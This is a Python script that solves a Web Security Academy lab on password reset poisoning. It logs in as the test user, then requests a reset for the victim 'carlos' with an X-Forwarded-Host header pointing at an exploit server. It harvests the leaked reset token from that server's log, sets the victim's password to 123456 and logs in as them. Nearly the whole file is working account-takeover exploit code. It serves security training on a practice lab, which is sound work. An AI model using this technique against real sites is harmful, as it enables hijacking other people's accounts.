# python authentication_solution_13.py -t https://0ad9005f03608b5780b01cce00a4003f.web-security-academy.net/ -u wiener -p peter -vu carlos -es https://exploit-0ace003d03d18b0c80a11bc001c10002.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import base64
import hashlib
from urllib.parse import urlparse


class AuthenticationExploit:
    def __init__(self, target_url, username, password, victim_username, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.victim_username = victim_username
        self.exploit_server = exploit_server.rstrip('/')
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        data = {
            "username": username,
            "password": password
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
    
        return res

    def logout(self, follow_redirects=False):
        logout_url = f"{self.url}/logout"

        res = self.session.get(logout_url, follow_redirects=follow_redirects)
        
        return res


    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"

        res = self.session.get(my_account_url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=id=\"user\-email\"\>).*(?=<\/span>)", res.text)

        return match[0]

    def forgot_password(self, username, exploit=False, follow_redirects=False):
        forgot_password_url = f"{self.url}/forgot-password"
        
        if exploit == True:
            exploit_host = urlparse(self.exploit_server).netloc
            header = {
                "X-Forwarded-Host": exploit_host
            }
        else:
            header = None

        data = {
            "username": username
        }

        res = self.session.post(forgot_password_url, data=data, headers=header, follow_redirects=follow_redirects)
        if "Please check your email for a reset password link." in res.text:
            return res

    def get_reset_password_url(self, follow_redirects=False):
        get_reset_password_url = f"{self.exploit_server}/email"

        res = self.session.get(get_reset_password_url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=target=\_blank\>).*(?=<\/a)", res.text)

        return match[0]
    
    def get_temp_forgot_password_token(self, follow_redirects=False):
        get_temp_forgot_password_token_url = f"{self.exploit_server}/log"

        res = self.session.get(get_temp_forgot_password_token_url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=\/forgot\-password\?)[^\s]+", res.text)

        return match[-1].split("=")[1]

    
    def exploit(self):
        self.login(username=self.username, password=self.password)
        email = self.my_account()
        print(f"[-] DEBUG: {email}")

        self.logout()

        self.forgot_password(username=email)

        reset_password_url = self.get_reset_password_url()
        print(f"[-] DEBUG URL: {reset_password_url}")
        temp_forgot_password_token = reset_password_url.split("=")[1]
        print(f"[-] DEBUG Token: {temp_forgot_password_token}")
        
        self.forgot_password(username=self.victim_username, exploit=True)
        
        
        temp_forgot_password_token = self.get_temp_forgot_password_token()
        print(f"[-] DEBUG Token: {temp_forgot_password_token}")

        data = {
            "temp-forgot-password-token": temp_forgot_password_token,
            "new-password-1": "123456",
            "new-password-2": "123456"
        }
        
        res = self.session.post(f"{reset_password_url.split("=")[0]}={temp_forgot_password_token}", data=data, follow_redirects=False)
        print(f"[-] DEBUG: {res.status_code}")
        if res.status_code == 302:
            print(f"[*] Successful change password {self.victim_username} to 123456")

        self.login(username=self.victim_username, password="123456", follow_redirects=False)
        res = self.login(username=self.victim_username, password="123456", follow_redirects=True)
        if "Congratulations, you solved the lab!" in res.text:
            print(f"[*] Solved lab!")

def main():
    parser = argparse.ArgumentParser(description="Lab: Password reset poisoning via middleware")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-vu", "--victim-username", required=True, help="Victim username (carlos)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.username, args.password, args.victim_username, args.exploit_server, args.proxy)
    exploit_bot.exploit()

if __name__ == "__main__":
    main()